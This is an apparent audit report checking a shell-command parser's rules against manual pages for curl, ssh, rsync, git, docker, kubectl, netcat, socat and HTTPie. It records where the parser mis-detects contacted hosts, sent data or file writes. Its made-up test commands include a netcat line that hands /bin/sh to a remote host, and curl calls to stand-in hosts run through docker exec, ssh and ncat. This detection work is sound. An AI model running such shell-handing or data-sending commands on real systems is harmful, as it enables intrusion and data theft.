| T-dexec | shellparse.py:734 | `docker exec` / `docker compose exec` options with a value: `-e --env --env-file -u --user -w --workdir --detach-keys --index` | none cited | docker/cli container_exec.md; docker/compose compose_exec.md (both fetched), Options tables | "`--env-file` \| `list`"; "`--index` \| `int`" | SUPPORTED | Union of the two pages: `--env-file`, `--detach-keys` only in docker exec; `--index` only in compose exec. Podman: no podman page opened ("not opened"). |
| T-dcompose | shellparse.py:735-736 | `docker compose` options before the sub-command with a value (10 names) | none cited | docker/compose compose.md, Options table | "`-f`, `--file` \| `stringArray`" | SUPPORTED | Exactly the non-bool entries of the table. |
| T-dglobal | shellparse.py:737 | `docker` global options with a value: `-H --host -c --context --config -l --log-level` | none cited | docker/cli docker.md, Options table | "`--tlscert` \| `string`" | PARTLY | Listed six right. Missing string options: `--tlscacert`, `--tlscert`, `--tlskey`. `docker --tlscert c.pem exec box sh -c "curl https://far.example/x"` ends the option walk at `c.pem`, so the exec command is not read (far.example missed). The `-H tcp://dock.example:2375` daemon host is not drawn. |
| T-gitV | shellparse.py:742-743 | git options before the sub-command with a next-word value: `-C -c` | GIT-MAN | git.adoc (saved), SYNOPSIS and OPTIONS | "[-C <path>] [-c <name>=<value>]" | SUPPORTED | The only two shown with a separate value. |
| T-gitEq | shellparse.py:744-745 | written only joined with `=`: `--git-dir --work-tree --namespace --config-env --list-cmds --attr-source`; bare form is skipped as unknown | GIT-MAN | git.adoc OPTIONS | "--git-dir=<path>::"; "--list-cmds=<group>[,<group>...]::" | SUPPORTED | All six are written only with `=` on the page. Skipping the bare form (`git --git-dir .git fetch URL` gives `option_form_not_in_manual`) follows the page; it loses the host. |
| T-gitPrint | shellparse.py:746-747 | print and exit: `--exec-path --html-path --man-path --info-path -v --version -h --help` | GIT-MAN | git.adoc OPTIONS | "If no path is given, 'git' will print the current setting and then exit." | PARTLY | `--exec-path` (bare), `--html-path`, `--man-path`, `--info-path` print and exit: supported. `-v/--version` and `-h/--help` print text, but the page says they are "internally converted to `git version ...`" / "`git help ...`" and `git --help clone` opens the manual page of `clone`; no contact either way, so the skip is harmless. |

#### Part 2. Per-program readings in `_interpret` and helpers

##### 2a. curl and wget (shellparse.py:1768-1788; no [src] in the block)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| C-curl-send | shellparse.py:1768-1774 | a request is a SEND when any of `-d --data* -F --form --form-string -T --upload-file --json` (curl) or `--post-data --post-file --body-data --body-file` (wget) is given, or `-X/--request/--method` is POST, PUT, PATCH or DELETE; otherwise a fetch (retrieval only) | none cited | curl man page `-d`, `-F`, `-T`, `--json`, `-G`, `-X`, Variables; wget manual `--post-data`, `--method`, `--body-data` | curl -d: "Send the specified data to a server."; -G: "makes all data ... to be used in an HTTP GET request" | PARTLY | Agrees with the pages for the listed options. Gaps: (1) `--expand-data`, `--expand-json`, `--expand-form` etc. (the `--expand-` prefix form, curl Variables section) send data but are not seen: `curl --expand-data x https://a.example/u` yields fetch only (C-curl-expand). (2) `-G` turns `-d` data into a GET query; reader still says send (data does leave in the URL, so "send" is a defensible reading, but it is our own). (3) `-X` value is upper-cased before the test; curl "passes on the verbatim string" and RFC 9110 9.1 says "The method token is case-sensitive", so `-X post` is not the POST method; reader says send (errs to send). (4) Other writing methods (`-X PROPFIND`/`MKCOL`/`MOVE`, named by curl's -X entry as WebDAV) are drawn as fetch, and get `fetched_known`. (5) `--url-query` adds data to the URL only (not a body): reader says fetch, consistent. |
| C-curl-dfile | shellparse.py:1775-1778 | `-d --data --data-binary --data-urlencode --data-ascii --json` value starting with `@` names a file read (not `--data-raw`) | none cited | curl man page `-d`, `--data-raw`, `--data-urlencode`, `--json` | -d: "If you start the data with the letter @, the rest should be a filename"; --data-raw: "does not have a special interpretation of the @ character" | PARTLY | Right for `@file` and for excluding `--data-raw` (`@-` is stdin; reader skips `-`). Missing: `--data-urlencode name@file` (page: "name@file" form) yields no read; `--url-query name@file` and `@file`, `-H @file`, `--variable name@file`, `--url @file` also read files and are not drawn. |
| C-curl-Ffile | shellparse.py:1779-1781 | `-F/--form name=@file` or `name=<file` names a file read (text before `;` options) | none cited | curl man page `-F` | "prefix the filename with an @ sign"; "To get the content part from a file, prefix the filename with the symbol <" | SUPPORTED | `--form-string` correctly not read (its entry: no special meaning of @ and <). |
| C-curl-urls | shellparse.py:1782-1785 | hosts come from URL-shaped operands and `--url` values; no-send requests are marked `fetched_known` | none cited | curl man page `--url`, URL section | "If you provide a URL without a leading "protocol://" scheme, curl guesses what protocol you want." | PARTLY | Scheme-less URLs (`curl a.example/x`) are not read at all (no host drawn). `--url @file` (curl 8.13+) reads URLs from a file: not drawn. Proxy hosts (`-x`, `--socks5`, `--preproxy`) are contacted and not drawn. |
| C-curl-outdir | shellparse.py:716 with 1757-1761 | `-o FILE` is a write of FILE relative to the working directory | none cited | curl man page `--output-dir` | "The specified output directory is prepended to the destination filename" | CONTRADICTED | `curl --output-dir out -o f.txt https://a.example/x` yields writes `/w/f.txt`; curl writes `out/f.txt`. |
| C-wget-send | shellparse.py:1768-1774 | wget `--post-data --post-file --body-data --body-file` or `--method POST/PUT/PATCH/DELETE` is a send | none cited | GNU wget manual `--post-data`, `--method`, `--body-data` | "Use POST as the method for all HTTP requests and send the specified data in the request body." | SUPPORTED | `--method` value is used verbatim by wget ("Wget will use whatever string is passed"); same upper-casing note as curl. `-O -` is stdout and gives no write (manual: "documents will be printed to standard output"). |

##### 2b. OpenSSH, mosh, scp, rsync (shellparse.py:1624-1640, 1789-1874)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| C-ssh-GV | shellparse.py:1789-1792 | `ssh -G` and `ssh -V` print and exit: nothing contacted | OPENSSH-SSH | ssh.1 `-G`, `-V` | -G: "print its configuration after evaluating Host and Match blocks and exit"; -V: "Display the version number and exit." | SUPPORTED | `ssh -Q cipher` (no destination) also draws nothing, consistent with the second synopsis form. |
| C-login | shellparse.py:1793-1814 | ssh, sftp, mosh: the first operand is `[user@]host` (or `ssh://` / `sftp://` URI); a login is a SEND | OPENSSH-SFTP (inner); none for the block | ssh.1 DESCRIPTION; sftp.1 DESCRIPTION; mosh.1 SYNOPSIS | ssh "connects and logs into the specified destination, which may be specified as either [user@]hostname or a URI" | PARTLY | The host forms are supported (mosh.1 synopsis "[user@]host"). "Send" is the reader's own reading (what is typed leaves the machine), not a manual statement. Hosts the call also contacts are not drawn: `-J jump` ("first making an ssh connection to the jump host"), `-W host:port`, `ProxyCommand`. `_login_host` also strips a `:path` from ssh targets; ssh has no such form (harmless). |
| C-ssh-cmd | shellparse.py:1815-1820, 1260-1276 | words after the ssh host are a remote command, read for hosts only; local variables known in this text are substituted into it | none cited | ssh.1 DESCRIPTION; POSIX XCU 2.2.2 (saved posix-V3_chap02.html) | ssh: "it will be executed on the remote host instead of a login shell"; POSIX: single-quotes "shall preserve the literal value of each character" | CONTRADICTED (narrow) | Reading the remote command for hosts follows ssh.1. But `_far_hosts` copies the local variable table into the remote reading, so a single-quoted `$U` (which the local shell does not expand and the remote shell expands with its own environment) gets the local value: `U=https://local.example; ssh box.example 'curl $U'` yields fetches `local.example`. With double quotes (`"curl $U"`) the local value is right. Errs toward drawing a host. |
| C-ssh-stdin | shellparse.py:1821-1824 | a here-document given to ssh is a script for the other machine, read for hosts only | none cited | ssh.1 DESCRIPTION | "If a command is specified, it will be executed on the remote host instead of a login shell." | PARTLY | Checked: `ssh box.example <<'X'` with `curl https://far.example/x` yields fetches far.example. The page does not say stdin is a script; that holds when no command is given (a login shell reads it) or the command is a shell reading stdin (`bash -s`). Our own reading, reasonable. |
| C-sftp-path | shellparse.py:1802-1812 | sftp target with a path not ending in `/` is a retrieval (fetch); with no path or a trailing `/` a login (send) | OPENSSH-SFTP | sftp.1 DESCRIPTION | "will retrieve files automatically if a non-interactive authentication method is used"; "An optional trailing slash can be used to force the path to be interpreted as a directory." | PARTLY | Fetch/send split follows the page. The retrieved file is written into the local working directory: not drawn as a write. A path without a trailing slash may still be a directory (then a login); reader says fetch. |
| C-scp-rsync | shellparse.py:1844-1859 | scp/rsync: every operand but the last is a source, the last the target; a remote source is a fetch (copied FROM), a remote target a send; local sources are reads, a local target a write | OPENSSH-SCP, RSYNC-MAN | scp.1 SYNOPSIS/DESCRIPTION; rsync.1.md SYNOPSIS | scp: "source ... target"; rsync: "Pull: rsync [OPTION...] [USER@]HOST:SRC... [DEST]" | PARTLY | Structure supported. Gaps: a local target directory (`.`) is skipped (`not_pathish`), so `scp user@box.example:/r.txt .` draws no write of `./r.txt`; `scp -R` (copy "directly between two remote hosts") is drawn as through the local host; value options missing from T-rsync-V become sources (C-rsync-backupdir). |
| C-remote-host | shellparse.py:1624-1640, 106 | remote operand forms: scp `[user@]host:[path]`, `scp://`; rsync `HOST:SRC`, `HOST::SRC`, `rsync://`; sftp `[user@]host[:path]`, `sftp://` | OPENSSH-SCP, RSYNC-MAN, OPENSSH-SFTP | scp.1 DESCRIPTION; rsync.1.md SYNOPSIS; sftp.1 DESCRIPTION | scp: "or a URI in the form scp://[user@]host[:port][/path]"; "Local file names can be made explicit using absolute or relative pathnames" | SUPPORTED | Checked: `rsync box.example::mod/x.txt here/`, `rsync rsync://box.example/mod/x.txt here/`, `scp a.txt scp://user@box.example:2222/d/` all draw the host (the earlier audit's R19 is fixed). `./a:b` stays local, as the page says. IPv6 `[addr]:path` is not read (skipped as a glob), a small gap. |
| C-rsync-one | shellparse.py:1860-1867 | rsync with one SRC and no DEST lists the source: remote = fetch, local = searched | RSYNC-MAN | rsync.1.md SYNOPSIS | "Usages with just one SRC argument and no DEST argument will list the source files instead of copying." | SUPPORTED | |
| C-rsync-backupdir | shellparse.py:618-619 with 1844-1859 | (consequence of T-rsync-V) | none cited | rsync.1.md `--backup-dir=DIR` | "you can either use the form `--option=param`, `--option param`" | CONTRADICTED | `rsync -av --backup-dir old src/ box.example:/d` yields reads `old` (drawn as a source sent to box.example); `old` is a directory on the receiving side. |

##### 2c. git, npm, docker / podman, kubectl, aria2c (shellparse.py:2019-2055, 2190-2245)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| C-git-opts | shellparse.py:2193-2201 | options before the sub-command are walked (`-C`/`-c` take a word); print-and-exit options stop; bare `=`-only options stop as unknown | GIT-MAN | git.adoc SYNOPSIS | "'git' [-v \| --version] [-h \| --help] [-C <path>] [-c <name>=<value>]" | SUPPORTED | `git -c http.proxy=http://proxy.example:3128 clone ...` does not draw the proxy (value skipped), and the clone host is drawn. |
| C-git-dir | shellparse.py:2213-2219 | `push` sends; every other sub-command contacts (fetch); hosts from scp-like `user@host:path` and whole http(s)/ftp/ws(s) URLs; `remote`, `config`, `commit`, `tag`, `notes` URLs not drawn | GIT-URLS (via _SCP_SPEC comment); none for the block | urls.adoc (fetched) GIT URLS | "`ssh://[<user>@]<host>[:<port>]/<path-to-git-repo>`"; "`[<user>@]<host>:/<path-to-git-repo>`" | CONTRADICTED | (1) `_SCP_SPEC` requires `user@`, but the page writes the user as optional: `git clone host.example:team/repo.git` yields nothing. (2) `_whole_urls` matches only http(s)/ftp/ws(s): `git clone ssh://git@host.example/team/repo.git` and `git clone git://host.example/repo.git` yield nothing; `git push ssh://git@host.example/r.git` misses a send. The push/other split is our own reading (push sends commits; clone/fetch/pull/ls-remote retrieve), consistent with the sub-command names. |
| C-git-remote | shellparse.py:2202-2212 | `git remote add <name> <URL>` / `set-url <name> <newurl>` stage the host into `.git/config`; nothing contacted; not read after `-C`/`--git-dir` | GIT-REMOTE, GIT-CONFIG-FILE | git-remote.adoc (fetched) SYNOPSIS and `add` | "With `-f` option, `git fetch <name>` is run immediately after the remote information is set up." | PARTLY | Staging is supported (checked: http, scp-like and ssh:// forms are staged via `_git_remote_host`). But `git remote add -f up https://host.example/r.git` contacts the host at once: reader draws no fetch (C-git-remote-f, CONTRADICTED). `set-url --add/--delete` forms: the first non-option word after the name is taken, fine. |
| C-npm | shellparse.py:2221-2233 | `npm config set key=value` / `key value` stages a URL host into `~/.npmrc` unless a location / global option is given | NPM-CONFIG, NPMRC | npm-config.md (fetched) `set` | "Modifies the user configuration file unless location is passed."; "`npm config set key value` is supported as an alias" | PARTLY | Supported for `npm config set`. The page's own synonym `npm set key=value` is not read. |
| C-docker-exec | shellparse.py:2234-2248 | `docker [global opts] [compose [opts]] exec [opts] CONTAINER COMMAND..`: the command runs inside the container and is read for hosts only | none cited | container_exec.md, compose_exec.md, docker.md | "Execute a command in a running container"; "Aliases: `docker container exec`, `docker exec`" | PARTLY | Supported for `docker exec` and `docker compose exec`. Not read: the alias `docker container exec` and options missing from T-dglobal; whole-URL arguments still reach the unknown-program fallback, so `docker container exec box sh -c "curl https://far.example/x"` loses the host. Podman: "not opened". |
| C-docker-cp | shellparse.py:2047-2054 | `docker cp SRC DEST`: a side without `:` is local (read / write); `-` is a tar stream | DOCKER-CP | container_cp.md (fetched) | "If you use a `:` in a local machine path, you must be explicit with a relative or absolute path" | CONTRADICTED (narrow) | `docker cp ./file:name.txt box:/tmp/` yields nothing; the page says `./file:name.txt` is a local path (should be a read). Also `docker container cp` (alias) is not read, and with an option before `cp` (`docker -H h cp ...`) `pos[0]` is not `cp`. |
| C-kube-apply | shellparse.py:2026-2037 | `kubectl apply -f/-k`: a whole-URL value is fetched, otherwise a read | KUBECTL-APPLY | kubectl_apply page Options | "-f, --filename strings ... The files, directories or URLs that contain the configurations to apply." | PARTLY | Supported. Lost when a global option with a value comes first (T-kube-V): `kubectl --context prod apply -f app.yaml` yields nothing. `-f -` is stdin (skipped). `apply` also sends the configuration to the API server (`-s`/kubeconfig): no host drawn, since the server is not in the command. |
| C-kube-cp | shellparse.py:2038-2045 | `kubectl cp SRC DEST`: a side without `:` is local | KUBECTL-CP | kubectl_cp page Synopsis/Examples | "kubectl cp <file-spec-src> <file-spec-dest>" | PARTLY | Examples show `<some-namespace>/<some-pod>:/tmp/foo` for the pod side. A local path containing `:` (for example a Windows drive path) is taken as a pod side; not stated on the page either way. |
| C-aria | shellparse.py:2019-2025 | aria2c: each URI operand is fetched (retrieval) | ARIA2C-MAN | aria2c.rst SYNOPSIS | "aria2c [<OPTIONS>] [<URI>\|<MAGNET>\|<TORRENT_FILE>\|<METALINK_FILE>] ..." | PARTLY | URI operands right. Torrent / metalink file operands are reads (not drawn); BitTorrent also uploads to peers (not drawn). Swallowed by `-R`/`-S` (T-aria-V). |

##### 2d. netcat family, socat, smbclient, xfreerdp (shellparse.py:955-1142, 1826-1843)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| C-nc-mode | shellparse.py:1035-1043 | nc: `-l`, `-U`, `-h` mean no host connection (skip) | OPENBSD-NC | openbsd-nc.1 `-l`, `-U`, `-h`, destination paragraph | -l: "Listen for an incoming connection rather than initiating a connection to a remote host."; "For Unix-domain sockets, a destination is required and is the socket path" | SUPPORTED | `nc -l box.example 1234` (listen address given) also skipped: right, it binds locally. |
| C-nc-send | shellparse.py:1044-1049 | nc destination is a host; a send, except `-z` and `-d` which only contact | OPENBSD-NC | openbsd-nc.1 `-z`, `-d`, CLIENT/SERVER MODEL | -z: "Only scan for listening daemons, without sending any data to them."; -d: "Do not attempt to read from stdin." | SUPPORTED | "Send" by default is the reader's reading of the CLIENT/SERVER section (typed text goes to the other side). `-u` (UDP) still a send: fine. Port ranges (`nn-mm`, "Port ranges may be specified") are in the port operand and never taken as a host. `-F` (pass the socket and exit) still connects. |
| C-nc-proxy | shellparse.py:1050-1054 | `-x proxy_address[:port]`: the proxy is contacted too (port stripped when one `:`) | OPENBSD-NC | openbsd-nc.1 `-x`, `-X` | "Connect to destination using a proxy at proxy_address and port." | SUPPORTED | `-X proxy_protocol` only picks the protocol; correctly not a host. An IPv6 proxy address (more than one `:`) is passed whole and fails the host test (skipped, not wrong). |
| C-nc-notread | shellparse.py:1019-1020, 1840-1843 | `nc.traditional`, `netcat.traditional` are left unread (`no_manual`) | none cited (comment points to docs/mapper-nc-reading-plan.md) | not opened (no traditional netcat page among the saved copies) | not opened | NOT IN MANUAL | No page for the traditional build was opened, so leaving it unread is consistent. Note the wider gap in T-nc-V: plain `nc`/`netcat` may be the traditional build on some systems; then `nc -e /bin/sh box.example 4444` runs a program, which the OpenBSD reading cannot see (reader: sends box.example only). |
| C-ncat | shellparse.py:1057-1077 | ncat: hostname is what is connected to; `-l/--listen`, `-U`, `--vsock`, `-h`, `--version` skip; send except `-z`, `--recv-only`; `--proxy` host contacted | NMAP-NCAT | nmap-ncat-man.html Connect Mode and Listen Mode; Options Summary | "In connect mode, the <hostname> and <port> arguments tell what to connect to."; "--recv-only            Only receive data, never send anything" | PARTLY | Mode split and send/contact split supported. Not read: the command run by `-e`/`-c`/`--sh-exec`/`--lua-exec` (also in listen mode: `ncat -lk -c "curl https://x.example" 8080` yields nothing); the page says "-c, --sh-exec <command>    Executes the given command via /bin/sh". |
| C-socat-hosts | shellparse.py:1080-1116 | socat: hosts are taken from address types that connect (TCP/UDP/OPENSSL/SCTP-CONNECT/DCCP/UDPLITE-CONNECT/…-SENDTO/-DATAGRAM, PROXY, SOCKS4/4A, SOCKS5-CONNECT, SOCKS5-LISTEN) at the parameter the page names; keywords case-insensitive | SOCAT-DOC | socat-doc.html ADDRESS SPECIFICATIONS, ADDRESS TYPES | "Keywords are case insensitive."; "SOCKS5-CONNECT:<socks-server>:<socks-port>:<target-host>:<target-port>" | PARTLY | Parameter positions match every heading checked (PROXY, SOCKS4, SOCKS4A, both SOCKS5-CONNECT forms, SOCKS5-LISTEN). Gap: the page's own example uses `SSL:server:4443,...` for an OpenSSL client, but `SSL` is not in `_SOCAT_HOST_FIRST`: `socat - SSL:box.example:443` yields nothing. EXEC/SYSTEM commands are not read (stated in the docstring). |
| C-socat-dir | shellparse.py:1119-1142 | socat is a send, except the read-only address (`-u` first, `-U` second, the part before `!!`), which is only contacted | SOCAT-DOC | socat-doc.html OPTIONS `-u`, `-U`; dual addresses | -u: "The first address is only used for reading"; "the first address is used by socat for reading data" | SUPPORTED | |
| C-smb | shellparse.py:955-990 | smbclient: `//server/service` is a send (a session); `-I IP` is the address connected (name then ignored); `-L host` lists (fetch); `-M host` sends a message | SMBCLIENT-MAN | smbclient.1.xml servicename, `-I`, `-L`, `-M` | -I: "the NetBIOS name component of the resource being connected to will be ignored"; -L: "look at what services are available on a server" | PARTLY | Host forms supported. "Session = send" is our own reading. With `-L name -I ip` both are drawn (name fetched, IP sent) although the listing goes to the IP only. `-L //server` (with slashes) is skipped as not a host; the page writes `-L host`. |
| C-rdp | shellparse.py:993-1016 | xfreerdp `/v:server[:port]` is a send; pipes, sockets, vsock and IPv6 literals are not drawn | FREERDP-MAN, FREERDP-CMDLINE | xfreerdp.1.in SYNOPSIS; cmdline.h option `v` | "Server hostname\|URL\|IPv4\|IPv6 or vsock://<number> or /some/path/to/pipe" | PARTLY | Supported for names. The `[file]` operand (an .rdp file read) is not drawn; IPv6 literals are skipped (a host the page allows). |

##### 2e. HTTPie / xh (shellparse.py:1536-1622)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| C-http-item | shellparse.py:1536-1555 | a request item's type is set by its separator, longest first (`:=@ ==@ := == =@ :@ = : @`); a backslash escapes a separator character | HTTPIE-DOCS-ITEMS | httpie-README.md Request items; File based separators; Escaping rules | "adding the `@` suffix to the operators above"; "`foo\==bar` will become a data key/value pair" | SUPPORTED | Checked the escape example by hand through the loop: `foo\==bar` gives separator `=`, value `bar`. |
| C-http-offline | shellparse.py:1574-1576 | `--offline`: no connection | HTTPIE-DOCS-OFFLINE | httpie-http.1 `--offline`; xh.1 `--offline` | "Build the request and print it but don't actually send it." | SUPPORTED | |
| C-xh-curl | shellparse.py:1574-1622 | (any xh call not `--offline` contacts the URL) | XH-MAN | xh.1 `--curl` | "Print a translation to a curl command." | CONTRADICTED | `xh --curl post a.example/api name=x` yields sends a.example; with `--curl` xh only prints a curl command line. `--curl-long` the same. |
| C-http-method | shellparse.py:1577-1585, 1599-1600 | METHOD is optional; a word of letters before the URL is a method (a known one, or a custom one like `AHOY`); without METHOD: GET with no body, POST with body | HTTPIE-DOCS-METHOD, XH-MAN | httpie-README.md HTTP method; Optional GET and POST; xh.1 METHOD | "you can use custom method names, for example: $ http AHOY pie.dev/post"; xh: "This defaults to GET, or to POST if the request contains a body." | SUPPORTED | |
| C-http-body | shellparse.py:1586-1597 | request data: data/raw-JSON/file items, `--raw`, a here-string, `<` redirect; `-I/--ignore-stdin` means no stdin body; `field@file`, `=@file` etc. name a file read | HTTPIE-DOCS-ITEMS, HTTPIE-DOCS-RAW | httpie-README.md Request items; Redirected Input; `--ignore-stdin` | "The universal method for passing request data is through redirected `stdin`" | PARTLY | Supported. Note the page says `field@file` upload fields are "Only available with `--form`, `-f` and `--multipart`"; the reader counts them as a body always (errs to send). `-d` (download) is correctly not a send (earlier audit H4 fixed). |
| C-http-url | shellparse.py:1601-1612 | scheme may be left out (`http://`, or `https://` for `https`/`xhs`); leading `:` is localhost | HTTPIE-DOCS-URL, XH-MAN | httpie-README.md URL shortcuts; xh.1 URL | xh: "A leading colon works as shorthand for localhost." | SUPPORTED | `--default-scheme` and xh `--https` change the scheme only (no host change). |
| C-http-dir | shellparse.py:1617-1622 | a body or method POST/PUT/PATCH/DELETE is a send; otherwise a fetch; `fetched_known` only when there is surely no body and the method is safe | HTTPIE-DOCS-METHOD; RFC9110-9.2.1 | as above; RFC 9110 9.2.1 | "the GET, HEAD, OPTIONS, and TRACE methods are defined to be safe" | SUPPORTED | Method name is upper-cased before the test (HTTPie's own README shows upper-case names; whether lower-case is accepted is not stated). |

#### Part 3. HTTP method sets

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| H-safe | shellparse.py:756 | safe methods: GET, HEAD, OPTIONS, TRACE | RFC9110-9.2.1 (comment at line 749) | RFC 9110 (fetched) 9.2.1 Safe Methods | "the GET, HEAD, OPTIONS, and TRACE methods are defined to be safe" | SUPPORTED | The `[src]` comment sits at line 749, above the POSIX-TEST and FIND rows, not next to the line it cites (cosmetic). |
| H-all | shellparse.py:757 | HTTP methods: the safe four plus POST, PUT, DELETE, CONNECT, PATCH | RFC9110-9.3, RFC5789 | RFC 9110 9.1 method table / 9.3; RFC 5789 section 2 | RFC 9110 table rows GET ... TRACE; RFC 5789: "PATCH is neither safe nor idempotent" | SUPPORTED | The eight RFC 9110 methods plus PATCH, PATCH outside the safe set: matches. The set is used only to spot a METHOD word in HTTPie/xh (line 1579) after upper-casing; RFC 9110 9.1: "The method token is case-sensitive", so `http patch ...` treated as PATCH is our own reading (HTTPie's README does not say lower-case names are upper-cased). |

#### Count

Rows checked: 73 (Part 1: 31 table rows; Part 2: 40 readings; Part 3: 2).

- SUPPORTED: 31
- PARTLY: 34
- NOT IN MANUAL: 1 (C-nc-notread: no page for traditional netcat was opened)
- CONTRADICTED: 7 (T-aria-V, C-curl-outdir, C-ssh-cmd [narrow], C-rsync-backupdir, C-git-dir, C-docker-cp [narrow], C-xh-curl)
- PARTLY rows that also hold one contradicted case (listed in the table below): C-curl-send (`--expand-data`),
  T-aria-W (`-o` under `-d`), T-kube-V (`--context`), C-git-remote (`remote add -f`).
- Rows with no [src] cited: all 9 curl/wget rows, T-rsync-V, T-rsync-R, T-ssh-V, T-sftp-V, T-mosh-V, T-dexec,
  T-dcompose, T-dglobal, C-ssh-cmd, C-ssh-stdin, C-docker-exec, C-nc-notread, and the ssh/sftp/mosh login block
  (C-login cites OPENSSH-SFTP only for the inner sftp path lines). There is no CURL or WGET id in reading_sources.json.

#### CONTRADICTED rows: made-up example and what the reader yields

| row | made-up command | what the manual says happens | reader yields |
|---|---|---|---|
| T-aria-V (-R) | `aria2c -R https://a.example/f.iso` | `-R [true\|false]` takes no separate word; the URI is downloaded | progs aria2c only; no host |
| T-aria-V (-S) | `aria2c -S https://a.example/f.torrent` | `-S` takes no separate word; the URI is the torrent | no host |
| C-aria-out (T-aria-W) | `aria2c -d dl -o f.iso https://a.example/f.iso` | file is `dl/f.iso` ("always relative to the directory given in --dir") | writes `dl` and `f.iso` |
| C-curl-outdir | `curl --output-dir out -o f.txt https://a.example/x` | writes `out/f.txt` | writes `/w/f.txt` |
| C-curl-expand (in C-curl-send) | `curl --expand-data x https://a.example/u` | `--expand-data` is `--data` with variable expansion: a POST send | fetches a.example |
| C-rsync-backupdir | `rsync -av --backup-dir old src/ box.example:/d` | `old` is the value of `--backup-dir` (a directory on the receiver) | reads `old` and `src/`, sends box.example |
| C-git-dir (scp-like, no user) | `git clone host.example:team/repo.git` | scp-like `[<user>@]<host>:/<path>`, user optional | nothing |
| C-git-dir (ssh://, git://) | `git clone ssh://git@host.example/team/repo.git`; `git push ssh://git@host.example/r.git` | ssh:// and git:// are git URL forms | nothing (send missed for push) |
| C-git-remote-f | `git remote add -f up https://host.example/r.git` | "`git fetch <name>` is run immediately" | staged write only; no fetch |
| C-xh-curl | `xh --curl post a.example/api name=x` | prints a curl command; no request | sends a.example |
| C-kube-context (T-kube-V) | `kubectl --context prod apply -f app.yaml` | `--context string` takes a value; `apply -f app.yaml` reads app.yaml | nothing |
| C-ssh-cmd (narrow) | `U=https://local.example; ssh box.example 'curl $U'` | single quotes keep `$U` literal; the remote shell expands it with its own environment | fetches local.example |
| C-docker-cp (narrow) | `docker cp ./file:name.txt box:/tmp/` | `./file:name.txt` is a local path | nothing (read missed) |

### rows-D-file-readings

### Rows D: program lists, per-program file readings, word filters (shellparse.py)

Code: kavach/lineage/shellparse.py in the `joined` worktree (read only). Reader runs were made with made-up
commands and cwd `/w`. Manual pages used: saved copies in the mapper-rules-sources folder (bash.1,
posix-V3_chap02.html, posix-xbd-chap03.html, coreutils.texi, diffutils.texi, tar.texi, fd.1, ack, ag.1.md,
perlrun.pod, bat.1.in, posix-awk.html, posix-cp.html, posix-tee.html, posix-uniq.html, xxd.1, macos-zgrep,
macos-hier.7, mawk.1, gawk-invoking.html), plus pages fetched this session: POSIX 2024 utility pages (cat head
tail more wc diff cmp sort cut nl od strings file comm fold grep sed test find dd mkdir chmod chown mv ln rm
rmdir unlink touch readlink realpath ls du cd uniq), man7 find(1), jq.1.prebuilt, less.nro (gwsw/less),
ripgrep template.rg.1 and flags/defs.rs, yq cmd/root.go and cmd/utils.go, GNU gawk "Options" and "Inplace"
pages, GNU sed "Command-Line Options", and local `man md5`, `man file`, `man find` (macOS).

#### Part 1. Program sets (lines ~479-501)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short) | verdict | note |
|---|---|---|---|---|---|---|---|
| D1.1 | shellparse.py:481 PATTERN_FIRST grep | first operand of grep is the pattern | none cited | POSIX grep, OPERANDS | "pattern_list ... file A pathname of a file to be searched" | SUPPORTED | `-e`/`-f` move the pattern to an option (PATTERN_OPTS handles that). |
| D1.2 | :481 PATTERN_FIRST egrep, fgrep | same as grep | none cited (comment cites MACOS-ZGREP for zgrep only) | macOS zgrep(1) NAME/DESCRIPTION; POSIX grep RATIONALE | "zgrep, zegrep, and zfgrep act like grep, egrep, and fgrep" | SUPPORTED | POSIX grep rationale: egrep/fgrep "likely to be supported ... as implementation extensions". |
| D1.3 | :481 PATTERN_FIRST zgrep | same as grep | MACOS-ZGREP | macOS zgrep(1) SYNOPSIS | "[pattern] [file ...]" | SUPPORTED | |
| D1.4 | :481 PATTERN_FIRST rg | first operand is the pattern | none cited | ripgrep template.rg.1 SYNOPSIS | "rg [OPTIONS] PATTERN [PATH...]" | SUPPORTED | `--files` form has no PATTERN (handled in _interpret). |
| D1.5 | :481 PATTERN_FIRST ag | first operand is the pattern | none cited here (AG-MAN used later) | ag.1.md SYNOPSIS | "`ag` [_options_] _pattern_ [_path ..._]" | SUPPORTED | |
| D1.6 | :481 PATTERN_FIRST ack | first operand is the pattern | none cited here | ack POD SYNOPSIS | "ack [options] PATTERN [FILE...]" | SUPPORTED | `ack -f` has no PATTERN (handled). |
| D1.7 | :481 PATTERN_FIRST sed, gsed | first operand is the script | none cited | POSIX sed SYNOPSIS | "sed [-En] script [file...]" | SUPPORTED | gsed: GNU sed name, no page cited. |
| D1.8 | :481 PATTERN_FIRST awk | first operand is the program text | none cited | POSIX awk SYNOPSIS | "awk [-F sepstring] [-v assignment]... program" | SUPPORTED | |
| D1.9 | :481 PATTERN_FIRST gawk | same as awk | GAWK-INVOKING | gawk manual 2.1 Invoking and 2.2 Options | "awk [ options ] [ -- ] ' program ' file ..." | PARTLY | gawk `-i source-file` / `--include source-file` takes a value and is not known to the reader, so the included file is taken as the program and the real program text as a file: `gawk -i lib.awk '{print}' data.csv` gives reads data.csv only (lib.awk not read; `{print}` dropped as glob). `gawk -i inplace '{print}' data.csv` edits data.csv in place (gawk Inplace page) but the reader yields reads only. |
| D1.10 | :481 PATTERN_FIRST mawk | same as awk | MAWK-MAN | mawk.1 SYNOPSIS | "'program text' [file ...]" | SUPPORTED | |
| D1.11 | :482 PATTERN_FIRST jq, gojq | first operand is the filter | none cited (JQ-MAN used later) | jq.1.prebuilt SYNOPSIS | "jq [options...] filter [files...]" | SUPPORTED | gojq: no page opened. |
